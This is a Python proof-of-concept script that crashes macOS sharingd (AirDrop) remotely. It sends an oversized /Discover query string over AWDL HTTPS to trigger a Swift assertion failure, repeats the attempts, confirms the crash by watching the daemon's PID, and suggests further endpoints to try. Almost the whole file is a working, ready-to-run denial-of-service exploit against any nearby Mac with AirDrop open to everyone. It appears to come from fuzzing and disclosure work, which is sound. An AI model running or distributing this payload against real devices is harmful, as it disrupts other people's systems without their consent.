#!/usr/bin/env python3
"""
Standalone crash reproducer for sharingd Swift assertion failure.

Sends a /Discover request with an oversized URL query parameter that
triggers a Swift _assertionFailure in sharingd's request routing code.

This crash was found by AirFuzz coverage-guided fuzzer (2026-02-11).

Crash signature:
  Exception Type: EXC_BREAKPOINT (SIGTRAP) — Swift assertion failure
  Faulting Thread Queue: com.apple.root.default-qos.cooperative
  Stack: _assertionFailure → sharingd+0x519090 → sharingd+0x295B8C →
         sharingd+0x40C375 → sharingd+0x3D4BC9 → sharingd+0x1CE509 →
         sharingd+0x3ECE61 → sharingd+0x1CE891 →
         completeTaskWithClosure(swift::AsyncContext*, swift::SwiftError*)

Usage:
  python3 reproduce_crash.py [--awdl-ip IP] [--port PORT] [--repeat N]
  
  Requires AirDrop set to "Everyone" on the target Mac.
  Must be run from a machine that can reach the target over AWDL.
"""

import argparse
import os
import socket
import ssl
import subprocess
import sys
import time


def get_awdl_ip():
    """Get the local AWDL link-local IPv6 address."""
    try:
        out = subprocess.check_output(
            ["ifconfig", "awdl0"], text=True, stderr=subprocess.DEVNULL
        )
        for line in out.splitlines():
            line = line.strip()
            if line.startswith("inet6 fe80"):
                ip = line.split()[1].split("%")[0]
                return ip
    except Exception:
        pass
    return None


def get_sharingd_pid():
    """Get sharingd PID."""
    try:
        out = subprocess.check_output(["pgrep", "-x", "sharingd"], text=True)
        return int(out.strip().splitlines()[0])
    except Exception:
        return None


def send_request(target_ip, port, endpoint, body=b"", timeout=10.0):
    """Send an HTTPS request to sharingd over AWDL."""
    scope_id = socket.if_nametoindex("awdl0")

    raw = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
    raw.settimeout(timeout)
    # SO_RECV_ANYIF to allow AWDL
    raw.setsockopt(socket.SOL_SOCKET, 0x1104, 1)

    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2

    try:
        raw.connect((target_ip, port, 0, scope_id))
        tls = ctx.wrap_socket(raw, server_hostname=None)

        # Build HTTP/1.1 request
        http = (
            f"POST /{endpoint} HTTP/1.1\r\n"
            f"Host: [{target_ip}]:{port}\r\n"
            f"Content-Length: {len(body)}\r\n"
            f"Content-Type: application/octet-stream\r\n"
            f"Connection: close\r\n"
            f"\r\n"
        ).encode() + body

        tls.send(http)

        # Read response
        buf = b""
        tls.settimeout(3.0)
        while True:
            try:
                c = tls.recv(65536)
                if not c:
                    break
                buf += c
                if b"\r\n\r\n" in buf:
                    break
            except (socket.timeout, ssl.SSLError):
                break

        tls.close()
        return buf
    except Exception as e:
        try:
            raw.close()
        except Exception:
            pass
        return None


def warmup(target_ip, port):
    """Send a legit /Discover to ensure sharingd's HTTPS server is active."""
    import plistlib
    body = plistlib.dumps({
        'SenderComputerName': 'CrashPoC',
        'SenderModelName': 'MacBookPro18,3',
    }, fmt=plistlib.FMT_BINARY)

    resp = send_request(target_ip, port, "Discover", body)
    if resp:
        status_line = resp.split(b"\r\n")[0].decode(errors="replace")
        return status_line
    return None


def main():
    parser = argparse.ArgumentParser(description="sharingd crash reproducer")
    parser.add_argument("--awdl-ip", help="Target AWDL IPv6 (default: auto-detect self)")
    parser.add_argument("--port", type=int, default=8770, help="AirDrop HTTPS port")
    parser.add_argument("--repeat", type=int, default=3, help="Number of crash attempts")
    parser.add_argument("--overflow-size", type=int, default=8000,
                        help="Size of overflow string in URL query")
    parser.add_argument("--skip-warmup", action="store_true")
    args = parser.parse_args()

    target_ip = args.awdl_ip or get_awdl_ip()
    if not target_ip:
        print("ERROR: Cannot find AWDL IP. Specify with --awdl-ip")
        sys.exit(1)

    print(f"Target: [{target_ip}]:{args.port}")
    print(f"Overflow size: {args.overflow_size} bytes")
    print()

    pid_before = get_sharingd_pid()
    print(f"sharingd PID: {pid_before}")

    if not args.skip_warmup:
        print("\n[1] Sending warmup /Discover request...")
        status = warmup(target_ip, args.port)
        if status:
            print(f"    Response: {status}")
        else:
            print("    No response (sharingd HTTPS server may not be active)")
            print("    Ensure AirDrop is set to 'Everyone'")

    # Build the crash payload
    overflow = "A" * args.overflow_size
    crash_endpoint = f"Discover?{overflow}"

    print(f"\n[2] Sending crash payload ({len(crash_endpoint)} byte endpoint)...")
    for i in range(args.repeat):
        pid_now = get_sharingd_pid()
        if pid_now != pid_before:
            print(f"\n*** CRASH CONFIRMED! sharingd PID changed: {pid_before} → {pid_now}")
            print("    Exception: EXC_BREAKPOINT (SIGTRAP) — Swift assertion failure")
            print("    Check: ~/Library/Logs/DiagnosticReports/sharingd-*.ips")
            return

        print(f"    Attempt {i+1}/{args.repeat}...", end=" ", flush=True)
        resp = send_request(target_ip, args.port, crash_endpoint, b"")
        if resp:
            status_line = resp.split(b"\r\n")[0].decode(errors="replace")
            print(f"Response: {status_line}")
        else:
            print("No response (connection failed/refused)")

        time.sleep(2)

    pid_after = get_sharingd_pid()
    if pid_after != pid_before:
        print(f"\n*** CRASH CONFIRMED! sharingd PID changed: {pid_before} → {pid_after}")
        print("    Exception: EXC_BREAKPOINT (SIGTRAP) — Swift assertion failure")
        print("    Check: ~/Library/Logs/DiagnosticReports/sharingd-*.ips")
    else:
        print(f"\nsharingd survived (PID {pid_after} unchanged)")
        print("The crash may require specific timing or AirDrop state to trigger.")
        print("Try also: --overflow-size 16000  or different endpoints:")
        print("  * /Discover;param=value")
        print("  * /*")
        print("  * /Discover/extra/path")


if __name__ == "__main__":
    main()
